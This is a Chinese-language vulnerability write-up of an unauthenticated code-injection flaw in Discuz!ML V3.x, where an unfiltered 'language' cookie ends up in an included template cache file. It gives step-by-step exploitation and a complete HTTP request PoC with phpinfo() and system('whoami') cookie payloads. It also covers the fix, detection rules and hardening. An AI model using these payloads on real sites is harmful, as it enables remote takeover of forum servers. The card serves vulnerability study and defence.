---
id: web-php-rce-discuzml-language-cookie-template-cache-code-injection
title: Discuz!ML V3.x 语言 Cookie 代码注入：language 未过滤进入 DISCUZ_LANG → template() 模板缓存文件名可控 → include 执行注入 PHP
type: scenario
domain: web
path: web/php/rce
technique: discuzml-language-cookie-discuz-lang-template-cache-code-injection
tags:
- php
- discuz
- discuzml
- cms
- code-injection
- cookie
- template-cache
- rce
cve: []
severity: critical
confidence: high
status: verified
affected_versions: Discuz!ML V3.x（原文标题；示例页脚为 Discuz! X3.4 MultiLingual Rev.873）
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1299
  verified_at: '2026-12-15T08:43:55+08:00'
  notes: 已对照原文全文与 8 张图核对：language Cookie 未过滤→define('DISCUZ_LANG')（图 05 第 303-307/341 行）、template() 第 644 行 $cachefile 拼接、en'.1.' 报错回溯 data/template/…tpl.php:3（图 01）、phpinfo() 回显（图 04）、64 处/55 文件（图 06）、页脚 Discuz! X3.4 MultiLingual Rev.873（图 07）及 str_replace 修复均与原文一致；currentlang() 行号按图 05 改为约 2061；affected_versions 依标题 V3.X 与页脚信息保留；未实测
url: /docs/web/php/rce/web-php-rce-discuzml-language-cookie-template-cache-code-injection/
draft: false
kb_aliases:
- Discuz!ML 代码注入
- Discuz ML language cookie RCE
- DISCUZ_LANG 代码注入
- 模板缓存文件名注入
- Discuz!ML V3.X RCE
---

## 一句话结论

Discuz!ML（多语言版）`source/class/discuz/discuz_application.php` 从 Cookie `language` 直接取 `$lng = strtolower($this->var['cookie']['language'])`，完全没有任何过滤（GET 的 language 反而有已配置语言白名单校验），随后 `define('DISCUZ_LANG', $lng)`；该常量被 `source/function/function_core.php` 的 `template()` 第 644 行拼进模板缓存路径 `./data/template/{DISCUZ_LANG}_{STYLEID}_{templateid}_{file}.tpl.php`，攻击者把 Cookie 设成 `en'.system("whoami").';` 之类即可让模板缓存文件名/编译产物被插入恶意 PHP 代码，经 `include_once` 执行，前台未登录即可 RCE（PoC 用 `en'.phpinfo().';` 直接打出 phpinfo 页）。

## 原理

- **定位**：PoC 在 `language` Cookie 中填 `en'.1.'` 触发 Discuz 报错，debug 回溯到 `data/template/en'.1.'_1_1_common_header_portal_index.tpl.php` 第 3 行 `break()` 的语法错误（`syntax error, unexpected '.1' (T_DNUMBER)`），说明 Cookie 值被原样带入模板缓存相关路径。调用链：`source/module/portal/portal_index.php` 第 32 行 `include_once template('diy:portal/index');` → `template()` 在 `source/function/function_core.php`（第 524–655 行）。
- **DISCUZ_LANG 来源**（`source/class/discuz/discuz_application.php`）：
  - 第 303-307 行：`if($this->var['cookie']['language']) { $lng = strtolower($this->var['cookie']['language']); }` —— 从 Cookie 取值，无任何过滤；
  - 第 311-319 行 GET 的 `language` 反而有 `isset($this->var['config']['languages'][$tmp])` 白名单校验（走不通）；
  - 第 341 行：`define('DISCUZ_LANG', $lng);`（默认值来自 `config['output']['language']`）。
- **拼接点**（`source/function/function_core.php` 第 644 行）：
  ```php
  $cachefile = './data/template/'.DISCUZ_LANG.'_'.(defined('STYLEID') ? STYLEID.'_' : '_').$templateid.'_'.str_replace('/', '_', $file).'.tpl.php';
  ```
  `$file` 做了 `/`→`_` 处理，但 `DISCUZ_LANG` 未做任何过滤直接拼接；`template()` 返回该路径并生成/刷新编译后的模板缓存，调用方 `include_once template(...)` 包含执行 → 攻击者可控的 `DISCUZ_LANG` 内容被插入模板缓存（文件名与编译产物）导致代码注入。
- **其他使用点**：`currentlang()`（function_core.php 约 2061 行起）在 output.language 非 zh_cn/zh_tw 时执行 `return strtoupper(DISCUZ_LANG).'_UTF8';`，同样直接使用了该受控常量。
- **攻击面**：源码检索 `include_once template(` 共 64 处、55 个文件，约 60 多个页面可用（原文）；例如前台 `/forum.php` 论坛首页、`/portal.php` 门户页（原文 PoC 验证均成功）。
- **为什么未登录可打**：Cookie `language` 在多语言版应用初始化阶段（`discuz_application` 构造）就被读取并定义常量，之后任何调用 `template()` 的前台页面都会触发，无鉴权要求。

## 触发条件

- 目标为 Discuz!ML（codersclub 多语言版）V3.x，且未打修复补丁（示例站为 Discuz! X3.4 MultiLingual Rev.873）。
- 攻击者能向任意调用 `template()` 的前台页面（如 `/portal.php`、`/forum.php`）发送带 `language` Cookie 的请求；
- Cookie 名前缀需与站点一致（`{cookiepre}language`，示例站 `Z3T2_2132_language`，前缀见 config_global.php 的 cookiepre）。

## 利用步骤

1. 确认目标是 Discuz!ML（多语言版）。
2. 从站点任意响应/已知配置确定 cookie 前缀（如 `Z3T2_2132_`），构造 `language` Cookie 值为 `en'.phpinfo().';`（`en` 需为已存在的语言键或任意可用前缀）。
3. 带着该 Cookie 请求 `/forum.php` 或 `/portal.php`：
   ```text
   GET /forum.php HTTP/1.1
   Host: test.com
   Cookie: Z3T2_2132_saltkey=UoA95q3Q; Z3T2_2132_language=en'.phpinfo().'; Z3T2_2132_sid=fENq7z; ...
   ```
   响应直接输出 phpinfo 页面（图 04，PHP Version 7.2.7），证明代码执行。
4. 换命令执行 payload：`en'.system("whoami").';`（原文 PoC）。
5. 批量按 `template()` 调用点换入口页面（64 处/55 文件，约 60+ 页面可用），如 `/forum.php` 首页。

## PoC

```text
GET /forum.php HTTP/1.1
Host: test.com
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.14; rv:68.0) Gecko/20100101 Firefox/68.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Connection: close
Cookie: Z3T2_2132_saltkey=UoA95q3Q; Z3T2_2132_language=en'.phpinfo().'; Z3T2_2132_lastvisit=1562765759; Z3T2_2132_sid=fENq7z; Z3T2_2132_lastact=1562769440%09index.php%09; Z3T2_2132_sendmail=1; Z3T2_2132_onlineusernum=1
Upgrade-Insecure-Requests: 1
```

```text
# 命令执行变体（原文）
Cookie: Z3T2_2132_language=en'.system("whoami").';

# 报错定位变体（原文用 en'.1.' 触发异常，回溯到）
data/template/en'.1.'_1_1_common_header_portal_index.tpl.php:3 break()
```

修复（原文，在 `source/class/discuz/discuz_application.php` 第 338 行之后、341 行之前加入）：

```php
$lng = str_replace("(","",$lng);
$lng = str_replace(")","",$lng);
$lng = str_replace("'","",$lng);
$lng = str_replace('"',"",$lng);
$lng = str_replace('`',"",$lng);
```

## 变体与关联

- 同类 Discuz 漏洞卡：[[web-php-rce-discuz-globals-cookie-overwrite-preg-replace-e]]（globals Cookie 覆盖 → preg_replace /e）、[[web-php-rce-discuz-install-lock-reinstall-tablepre-config-injection]]、[[web-php-discuz-utility-convert-saveconfig-key-injection-webshell]]。
- 变体：`DISCUZ_LANG` 还会流向 `currentlang()` 的 `strtoupper(DISCUZ_LANG).'_UTF8'` 等语言相关路径；GET `language` 参数受 `config['languages']` 白名单保护而 Cookie 路径不受保护，审计时应关注 Cookie 分支。
- 边界：仅 codersclub 的 Discuz!ML 多语言版有 `language` Cookie 逻辑（原版 Discuz X 无此特性）；Cookie 前缀需匹配站点 cookiepre；若已按原文过滤括号/引号/反引号则不可利用。

## 检测与防御

- 检测：请求 Cookie 的 `language` 值含 `'`、`"`、`(`、`)`、`` ` `` 或 `system`/`phpinfo` 等；`data/template/` 下出现带引号的异常模板缓存文件名；WAF 匹配 `language=` Cookie 中的引号/函数调用。
- 修复：在 `discuz_application.php` 中按原文过滤 `( ) ' " \``（或改为 `isset($config['languages'][$lng])` 白名单，与 GET 逻辑一致）；升级 Discuz!ML 到修复版；WAF 加规则。
- 加固：对 `data/template` 目录做文件监控；避免模板缓存文件名拼接未校验的外部输入。
